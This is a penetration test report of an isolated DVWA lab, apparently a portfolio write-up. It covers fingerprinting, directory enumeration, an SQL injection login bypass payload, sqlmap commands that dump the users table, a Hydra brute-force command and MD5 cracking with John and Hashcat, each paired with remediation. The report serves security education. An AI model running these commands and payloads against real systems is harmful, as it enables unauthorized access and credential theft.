# Penetration Test Report — The Insider Threat
### Web Application Security Assessment | DVWA

---

## Cover Details

| Field | Details |
|-------|---------|
| Target | DVWA (Damn Vulnerable Web Application) v1.10 |
| Target IP | 192.168.56.101 |
| Environment | Isolated VirtualBox Lab — Host-Only Network |
| Attacker | Kali Linux 2022.4 — 192.168.56.102 |
| Assessment Type | Black-Box Web Application Penetration Test |
| Overall Risk | CRITICAL |

---

## 1. Executive Summary

This report documents a web application penetration test conducted against DVWA deployed in an isolated local lab. The assessment was performed as a black-box engagement, starting with zero prior knowledge of the application and working through full reconnaissance, scanning, exploitation, and post-exploitation phases.

The scenario models an insider threat — an attacker with internal network access attempting to compromise a corporate HR web application, extract user credentials, and escalate privileges. Five distinct vulnerabilities were identified and exploited, ranging from information disclosure to critical SQL Injection.

### Findings Summary

| ID | Finding | Severity | CVSS |
|----|---------|----------|------|
| F-01 | Web Fingerprinting — Tech Stack Disclosure | Informational | 2.1 |
| F-02 | Hidden Directory & Config File Exposure | Medium | 5.3 |
| F-03 | SQL Injection — Authentication Bypass | Critical | 9.8 |
| F-04 | Brute Force — No Account Lockout | High | 7.5 |
| F-05 | MD5 Hash Extraction & Offline Cracking | Critical | 9.0 |

**Overall Risk: CRITICAL.** Two critical findings — unauthenticated SQL Injection enabling full authentication bypass, and unsalted MD5 password hashing allowing all credentials to be recovered in seconds — combine into a complete attack chain from zero access to full account compromise.

---

## 2. Scope & Engagement Details

| Field | Details |
|-------|---------|
| Target Application | DVWA v1.10 |
| Target IP / Port | 192.168.56.101 — Port 80 (HTTP) |
| Target OS | Debian Linux 10 (Buster) |
| Attacker Machine | Kali Linux 2022.4 — 192.168.56.102 |
| Network | VirtualBox Host-Only Adapter — fully isolated |
| Web Stack | Apache 2.4.38 + PHP 5.6.40 + MySQL 5.7 |
| Assessment Type | Black-Box Web Application Penetration Test |
| Out of Scope | Production systems, DoS attacks, third-party services |

### Objectives

- Identify and exploit web application vulnerabilities in the target application
- Demonstrate authentication bypass via SQL Injection
- Assess credential storage strength and crack extracted hashes
- Enumerate hidden paths, exposed configuration files, and admin interfaces
- Document all findings with reproducible steps, CVSS scores, and remediation guidance

---

## 3. Methodology

The assessment followed the PTES (Penetration Testing Execution Standard) framework adapted for web application testing, aligned with the OWASP Testing Guide v4.

**Phase 1 — Reconnaissance:** Passive and active fingerprinting to identify the technology stack, server versions, and exposed metadata. Tools: Whatweb, Nikto, curl.

**Phase 2 — Scanning & Enumeration:** Directory brute-forcing and vulnerability scanning to map the application attack surface — discovering hidden paths, admin panels, config files, and backup files. Tools: Gobuster, OWASP ZAP.

**Phase 3 — Exploitation:** Active exploitation of identified vulnerabilities — SQL Injection for authentication bypass and data extraction, brute force against the login panel. Tools: Burp Suite, SQLMap, Hydra.

**Phase 4 — Post-Exploitation:** Offline cracking of extracted password hashes to recover plaintext credentials. Tools: John the Ripper, Hashcat.

**Phase 5 — Reporting:** Documentation of all findings with reproduction steps, CVSS scores, impact analysis, and remediation guidance.

---

## 4. Tools Used

| Tool | Version | Purpose |
|------|---------|---------|
| Whatweb | 0.5.5 | Web fingerprinting — identifies technology stack |
| Nikto | 2.1.6 | Web server scanner — misconfigs and outdated software |
| Gobuster | 3.1.0 | Directory brute-forcing — discovers hidden paths |
| OWASP ZAP | 2.12.0 | Passive/active web application scanner |
| Burp Suite | 2022.12 | HTTP proxy — intercepts and manipulates requests |
| SQLMap | 1.7 | Automated SQL injection detection and extraction |
| Hydra | 9.4 | Parallelised login brute-forcer |
| John the Ripper | 1.9 | Password hash cracking — dictionary attacks |
| Hashcat | 6.2.6 | GPU-accelerated hash cracking |

---

## 5. Recon Phase 1 — Web Fingerprinting

Before attempting any exploitation, the first step was fingerprinting the target to identify the technology stack, server versions, and missing security headers.

### Whatweb

```bash
whatweb http://192.168.56.101 -v
```

Returned: Apache 2.4.38 on Debian Linux, PHP 5.6.40, jQuery 1.10.2. Both Apache and PHP versions are end-of-life with multiple known CVEs. PHP 5.6 reached end-of-life in December 2018.

### Nikto

```bash
nikto -h http://192.168.56.101 -output nikto_scan.txt
```

Flagged: X-Frame-Options missing, X-XSS-Protection missing, X-Content-Type-Options missing, PHPSESSID cookie without HttpOnly flag, /config/ directory accessible, /phpinfo.php accessible.

### curl — Header Inspection

```bash
curl -I http://192.168.56.101
```

Response headers openly disclosed `Server: Apache/2.4.38 (Debian)` and `X-Powered-By: PHP/5.6.40` — both should be suppressed in production.

---

## 6. Recon Phase 2 — Directory & File Enumeration

### Gobuster

```bash
gobuster dir \
  -u http://192.168.56.101 \
  -w /usr/share/wordlists/dirb/common.txt \
  -x php,txt,bak,conf -t 30 \
  -o gobuster_out.txt
```

**Discovered paths:**

```
/config                (Status: 301)
/config/config.inc.php (Status: 200)  — DATABASE CREDENTIALS
/phpinfo.php           (Status: 200)  — SENSITIVE
/setup.php             (Status: 200)
/vulnerabilities       (Status: 301)
/.htaccess             (Status: 403)
```

### config.inc.php — Database Credentials Exposed

```bash
curl -s http://192.168.56.101/config/config.inc.php
```

Returned database credentials in plaintext:

```
$_DVWA[ 'db_server' ]   = '127.0.0.1';
$_DVWA[ 'db_database' ] = 'dvwa';
$_DVWA[ 'db_user' ]     = 'dvwa';
$_DVWA[ 'db_password' ] = 'p@ssw0rd';
```

---

## 7. Finding F-01 — Web Fingerprinting & Tech Disclosure

**Severity:** Informational | **CVSS:** 2.1 | `CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:L/I:N/A:N`

**Description:** Server technology stack disclosed in HTTP response headers including Apache 2.4.38 and PHP 5.6.40 — both end-of-life versions with known CVEs. Multiple HTTP security headers absent.

**Impact:** Enables targeted CVE research against specific software versions. Missing headers increase client-side attack surface.

**Remediation:** Set `ServerTokens Prod` and `ServerSignature Off` in Apache config. Set `expose_php = Off` in php.ini. Add all recommended OWASP security headers.

---

## 8. Finding F-02 — Hidden Directory & File Discovery

**Severity:** Medium | **CVSS:** 5.3 | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N`

**Description:** Directory brute-forcing revealed /config/config.inc.php accessible without authentication, containing MySQL database credentials in plaintext. phpinfo.php exposed full PHP runtime configuration.

**Impact:** Full database credentials recoverable by unauthenticated attacker. phpinfo.php reveals server document root and loaded modules.

**Remediation:** Move config files above the web root. Set `Options -Indexes`. Remove phpinfo.php from all non-development environments. Apply `.htaccess` deny rules on sensitive directories.

---

## 9. Finding F-03 — SQL Injection & Authentication Bypass

**Severity:** Critical | **CVSS:** 9.8 | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`

**Description:** The login form username parameter is directly interpolated into the SQL query without sanitisation, allowing manipulation of query logic. Authentication bypassed completely using a comment-based injection payload.

### Manual Exploitation — Burp Suite

```http
POST /login.php HTTP/1.1
Host: 192.168.56.101
Content-Type: application/x-www-form-urlencoded

username=admin'-- -&password=anything&Login=Login
```

Response: `HTTP/1.1 302 Found — Location: index.php` — login bypassed.

**Payload explanation:**

```
Input  : admin'-- -
Query  : SELECT * FROM users WHERE username='admin'-- - AND password='x'
Effect : Everything after -- is a SQL comment — password check skipped
Result : Returns admin record unconditionally
```

### SQLMap — Database Enumeration

```bash
sqlmap -u 'http://192.168.56.101/vulnerabilities/sqli/?id=1&Submit=Submit' \
  --cookie='PHPSESSID=a8c3f12de901b4;security=low' \
  --dbs --batch --level=2
```

Identified MySQL backend, enumerated databases: dvwa, information_schema, mysql.

### SQLMap — Users Table Dump

```bash
sqlmap -u 'http://192.168.56.101/vulnerabilities/sqli/?id=1&Submit=Submit' \
  --cookie='PHPSESSID=a8c3f12de901b4;security=low' \
  -D dvwa -T users --dump --batch
```

**Extracted records:**

| ID | User | Password Hash | Cracked |
|----|------|--------------|---------|
| 1 | admin | 5f4dcc3b5aa765d61d8327deb882cf99 | password |
| 2 | gordonb | e99a18c428cb38d5f260853678922e03 | abc123 |
| 3 | 1337 | 8d3533d75ae2c3966d7e0d4fcc69216b | charley |
| 4 | pablo | 0d107d09f5bbe40cade3de5c71e9e9b7 | letmein |
| 5 | smithy | 5f4dcc3b5aa765d61d8327deb882cf99 | password |

**Impact:** Complete authentication bypass with no credentials. Full extraction of all user data including hashed passwords. In production this constitutes a critical data breach.

**Remediation:** Replace all dynamic SQL with parameterized queries using PDO: `$stmt = $pdo->prepare('SELECT * FROM users WHERE username=? AND password=?'); $stmt->execute([$user,$pass]);`

---

## 10. Finding F-04 — Brute Force Attack on Login Panel

**Severity:** High | **CVSS:** 7.5 | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N`

**Description:** The login panel has no account lockout, rate limiting, or CAPTCHA. Hydra with rockyou.txt recovered valid credentials in under 60 seconds.

### Hydra — HTTP POST Form Attack

```bash
hydra \
  -l admin \
  -P /usr/share/wordlists/rockyou.txt \
  192.168.56.101 \
  http-post-form \
  '/login.php:username=^USER^&password=^PASS^&Login=Login:Login failed' \
  -V -t 16 -o hydra_results.txt
```

**Result:** `admin:password` recovered in 44 seconds.

**Impact:** Any account with a password in a common wordlist can be compromised with no server-side resistance. The attack leaves no application-level trace.

**Remediation:** Account lockout after 5 failed attempts. IP-level rate limiting via fail2ban. CAPTCHA on login form. Multi-factor authentication renders brute force irrelevant.

---

## 11. Finding F-05 — MD5 Hash Extraction & Cracking

**Severity:** Critical | **CVSS:** 9.0 | `CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:C/C:H/I:H/A:N`

**Description:** Password hashes extracted via SQL Injection were stored as unsalted MD5. MD5 was designed for speed — a GPU can test over 800 million MD5 hashes per second. All five hashes cracked in 2 seconds.

### John the Ripper — Dictionary Attack

```bash
john --format=raw-md5 \
  --wordlist=/usr/share/wordlists/rockyou.txt \
  hashes.txt

john --format=raw-md5 --show hashes.txt
```

**Result:** All 5 hashes cracked — 5 password hashes cracked, 0 left.

### Hashcat — GPU Verification

```bash
hashcat -m 0 -a 0 \
  hashes_only.txt \
  /usr/share/wordlists/rockyou.txt \
  -r /usr/share/hashcat/rules/best64.rule
```

**Hash speed comparison:**

| Algorithm | Hashes/sec (GPU) | Password Safe? |
|-----------|-----------------|----------------|
| MD5 | 800,000,000+ | No |
| SHA1 | 400,000,000+ | No |
| bcrypt (cost 12) | ~1,200 | Yes |
| Argon2id | ~500 | Yes |

**Impact:** All five accounts fully compromised. Recovered passwords usable for credential stuffing. Identical hashes for admin and smithy revealed password reuse without cracking.

**Remediation:** Replace MD5 with bcrypt: `password_hash($password, PASSWORD_BCRYPT, ['cost' => 12])`. Automatic per-user salting included. Force password resets for all existing users.

---

## 12. CVSS Summary Table

| ID | Vulnerability | CVSS | Severity | Priority |
|----|-------------|------|----------|---------|
| F-01 | Web Fingerprinting & Tech Disclosure | 2.1 | Informational | Low |
| F-02 | Hidden Directory & File Discovery | 5.3 | Medium | Medium |
| F-03 | SQL Injection — Auth Bypass | 9.8 | Critical | Immediate |
| F-04 | Brute Force — No Lockout | 7.5 | High | High |
| F-05 | MD5 Hash Storage & Cracking | 9.0 | Critical | Immediate |

---

## 13. Remediation Recommendations

### Immediate

**F-03 — Parameterized Queries:** Replace all dynamic SQL with PDO prepared statements. This eliminates the entire SQL Injection vulnerability class.

**F-05 — Replace MD5 with bcrypt:** Use `password_hash($pass, PASSWORD_BCRYPT, ['cost'=>12])`. Force password resets for all existing users.

### High

**F-04 — Lockout, Rate Limiting & MFA:** Account lockout after 5 failed attempts. Deploy fail2ban for IP-level rate limiting. Add CAPTCHA. Enforce MFA.

### Medium

**F-02 — Restrict Sensitive File Access:** Move config files above web root. Set `Options -Indexes` globally. Remove phpinfo.php. Use `.htaccess Require all denied` on sensitive directories.

### Low / Informational

**F-01 — Suppress Version Disclosure:** Set `ServerTokens Prod` and `ServerSignature Off`. Set `expose_php=Off`. Upgrade Apache and PHP to current supported versions. Add all OWASP recommended security headers.

---

## 14. Conclusion

This penetration test identified five vulnerabilities from Informational to Critical severity. The overall risk posture is rated CRITICAL — two critical findings combine into a complete unauthenticated attack chain: SQL Injection grants full application access, the extracted MD5 hashes are cracked in seconds, and the absence of brute force protections provides an additional credential recovery path.

| Finding Type | Count |
|-------------|-------|
| Critical | 2 |
| High | 1 |
| Medium | 1 |
| Informational | 1 |
| Overall Risk | CRITICAL |

All Critical and High severity findings have straightforward, well-understood fixes. Parameterized queries and bcrypt are non-negotiable security baselines for any web application handling user credentials.

---

*All activities were conducted in a fully isolated, authorized lab environment using DVWA — software designed for security education. No production systems, live infrastructure, or real user data were involved at any stage.*

---

_@kayShahbaaz (kayn0x)_
